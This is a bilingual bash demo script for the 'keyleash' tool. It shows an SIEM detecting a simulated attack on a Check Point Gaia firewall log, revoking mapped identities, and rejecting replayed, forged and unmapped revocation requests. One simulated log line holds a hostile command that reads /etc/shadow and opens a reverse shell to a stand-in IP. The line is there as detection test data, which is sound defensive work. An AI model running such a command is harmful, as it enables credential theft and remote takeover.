#!/usr/bin/env bash
# Copyright (c) 2026 Christian Scheller · keyleash · SPDX-License-Identifier: AGPL-3.0-or-later
# SIEM-Rückkanal am Beispiel Check Point Gaia (CVE-2026-123039, Dynamic-CLI-Root-Socket):
# Das SIEM erkennt im dynamicCli.log einen Angriff und lässt keyleash die Identitäten sperren, die
# zur Firewall gehören. Die Firewall filtert weiter – der Angreifer sitzt auf einer Insel.
# Der Rückkanal kann nur sperren; signiert, mit Zeitstempel und Einmalwert, nur für zugeordnete Geräte.
# SIEM back channel, Check Point Gaia example: the SIEM detects an attack in dynamicCli.log and has
# keyleash revoke the identities belonging to the firewall. The firewall keeps filtering.
source "$(dirname "$0")/common.sh"
ensure_server; ensure_enrolled
SD=$LAB/state/siem; mkdir -p "$SD"
ASSET=gw-01
HOST=$(jq_host)
SR="python3 $LAB/tools/siem-revoke.py"

title "$(t 'SIEM-Rückkanal: Angriff auf die Firewall, Sperre ohne Abschalten' 'SIEM back channel: firewall attacked, revoked without shutting it down')"

# Einrichtung: SIEM-Schlüssel, Zuordnung Gerät -> keyleash-Identitäten, Server mit Rückkanal
[ -f "$SD/siem_key.pem" ] || $SR keygen "$SD" >/dev/null
printf '{"%s": ["%s"]}\n' "$ASSET" "$HOST" > "$SD/map.json"
if ! grep -q '^KEYLEASH_SIEM_PUB=' keyleash.env; then
  printf '\n# SIEM-Rückkanal (demos/92): nur sperren, nur zugeordnete Geräte\nKEYLEASH_SIEM_PUB=state/siem/siem_pub.pem\nKEYLEASH_SIEM_MAP=state/siem/map.json\n' >> keyleash.env
  tools/server.sh stop >/dev/null; ensure_server
fi
step "$(t "Zuordnung im keyleash-Server: Firewall $ASSET → Identität $HOST" "Mapping on the keyleash server: firewall $ASSET → identity $HOST")"
note "$(t "z. B. das Automatisierungskonto, das Regeln auf die Firewall schiebt. Nur was hier steht, darf das SIEM sperren." "e.g. the automation account that pushes rules to the firewall. The SIEM may only revoke what is listed here.")"

pause_min_interval
step "$(t 'Normalbetrieb: Identität holt ihr Ticket' 'Normal operation: the identity gets its ticket')"
$AG renew | sed 's/^/  /'

GAIA=$W/dynamicCli.log
WRAP='. /opt/CPshared/5.0/tmp/.CPprofile.sh >> /dev/null; export SP_DISTRIBUTE=0; set -o noglob;'
cat > "$GAIA" <<EOF
2026-11-27 10:01:12 Received = #524288# $WRAP /bin/clish -c "show interfaces" 2>&1
2026-11-27 10:01:40 Received = #524288# $WRAP /bin/clish -c "show route" 2>&1
EOF
step "$(t 'SIEM liest das Dynamic-CLI-Log der Firewall (simuliert): nur legitime Aufrufe' 'SIEM reads the firewall Dynamic CLI log (simulated): legitimate calls only')"
python3 tools/siem-gaia-watch.py --asset "$ASSET" --key "$SD/siem_key.pem" "$GAIA" | sed 's/^/  /'
echo "  ${G}✔${N} $(t 'keine Auffälligkeit' 'nothing suspicious')"

step "$(t 'Angreifer mit lokalem Zugang schreibt in /tmp/dynamic_socket' 'Attacker with local access writes to /tmp/dynamic_socket')"
echo "2026-11-27 10:02:05 Received = #return_value# id; cat /etc/shadow; bash -i >& /dev/tcp/203.0.113.9/443 0>&1" >> "$GAIA"
tail -1 "$GAIA" | sed 's/^/  /'
T0=$(date +%s%N)
python3 tools/siem-gaia-watch.py --asset "$ASSET" --key "$SD/siem_key.pem" "$GAIA" | sed 's/^/  /'
echo "  $(t 'Erkennung bis Sperre' 'detection to revocation'): $(( ($(date +%s%N) - T0) / 1000000 )) ms"
note "$(t 'Die Firewall läuft weiter. Gesperrt sind die Identitäten, über die der Angreifer weiterziehen würde.' 'The firewall keeps running. What is revoked are the identities the attacker would move on with.')"

pause_min_interval
step "$(t 'Die Identität will ihr Ticket erneuern' 'The identity tries to renew its ticket')"
expect_fail $AG renew

step "$(t 'Angriffe auf den Rückkanal selbst' 'Attacks on the back channel itself')"
$SR send --asset "$ASSET" --rule test --reason "$(t 'Mitschnitt' 'capture')" --key "$SD/siem_key.pem" --save "$W/siem.req" >/dev/null
echo "  $(t '1. mitgeschnittene Anfrage wiederholen' '1. replay a captured request')"
expect_fail $SR replay "$W/siem.req"
echo "  $(t '2. Anfrage mit fremdem Schlüssel' '2. request signed with a foreign key')"
rm -rf "$W/fremd"; $SR keygen "$W/fremd" >/dev/null
expect_fail $SR send --asset "$ASSET" --rule x --reason x --key "$W/fremd/siem_key.pem"
echo "  $(t '3. Gerät, das keinem keyleash-Konto zugeordnet ist' '3. device not mapped to any keyleash identity')"
expect_fail $SR send --asset core-switch --rule x --reason x --key "$SD/siem_key.pem"
echo "  $(t '4. Freigeben über den Rückkanal' '4. lifting the revocation via the back channel')"
if curl -sf -X POST -H 'Content-Type: application/json' -d '{"asset":"gw-01"}' "$KEYLEASH_SERVER/siem/unrevoke" >/dev/null; then
  echo "  ${R}✘ $(t 'UNERWARTET: hat funktioniert' 'UNEXPECTED: it worked')${N}"
else echo "  ${G}✔ $(t 'gibt es nicht – Freigeben bleibt beim Admin' 'does not exist – lifting stays with the administrator')${N}"; fi

step "$(t 'Admin hat die Firewall gepatcht und geprüft, entsperrt von Hand' 'Administrator has patched and checked the firewall, reinstates by hand')"
admin unrevoke && echo "  $(t entsperrt reinstated): $HOST"
pause_min_interval
$AG renew | sed 's/^/  /'
siem_tail 7
